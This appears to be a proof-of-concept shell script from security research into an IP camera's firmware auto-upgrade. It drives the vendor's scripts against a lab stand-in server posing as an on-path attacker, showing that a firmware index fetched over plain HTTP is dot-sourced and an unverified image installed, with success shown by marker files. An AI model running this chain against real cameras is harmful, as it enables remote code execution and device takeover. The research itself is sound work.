#!/bin/sh
# PoC phase 2: the online auto-upgrade chain with the vendor's unmodified scripts and the vendor's
# real (busybox) wget. $1 is the index URL aistreamer passes to auto_check_new_fw (FW_INDEX_URL on a
# stock camera is http://download.acti.com/nocache/id=5927). The HTTP peer here is the lab stand-in
# server on the host (reached through the virtual NIC), playing the role of an on-path attacker.
export PATH=/lab/stub:/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/sbin:/usr/local/bin
mkdir -p /tmp/poc_nand /mtd_backup
IDX="$1"
rm -f /var/run/Fail /var/run/fw_status /var/run/PWNED_INDEX /var/run/PWNED_AUTO /tmp/check_new_fw_result /tmp/new_fw.bin
echo "[poc] index URL: $IDX"
echo "### [4] /etc/init.d/auto_check_new_fw \$URL 0 <isp-id> <version>: wget fetches the index over plain HTTP, then dot-sources it"
/etc/init.d/auto_check_new_fw "$IDX" 0 000000 V6.17.02
echo "[poc] auto_check_new_fw exit=$?"
echo "[poc] downloaded index (first lines): $(head -4 /tmp/firmware_auto_download_index.txt | tr '\n' '|')"
echo "[poc] /tmp/check_new_fw_result:"; cat /tmp/check_new_fw_result
echo "[poc] marker written by shell lines inside the fetched index: $(cat /var/run/PWNED_INDEX 2>/dev/null)"
sleep 3
echo "### [5] /etc/init.d/fw_auto_upgrade ENCODER: wget \$HREF\$FWLINK -> /etc/init.d/firmware save 1 /tmp/new_fw.bin 0"
/etc/init.d/fw_auto_upgrade ENCODER
echo "[poc] fw_auto_upgrade exit=$?  Fail=$(ls /var/run/Fail 2>/dev/null)  fw_status=$(cat /var/run/fw_status 2>/dev/null)  payload-marker=$(cat /var/run/PWNED_AUTO 2>/dev/null)"
echo "[poc] downloaded image was moved by the updater (firmware:46): $(ls -l /tmp/download.tgz | cut -c24-)"
echo "### PHASE2-END"
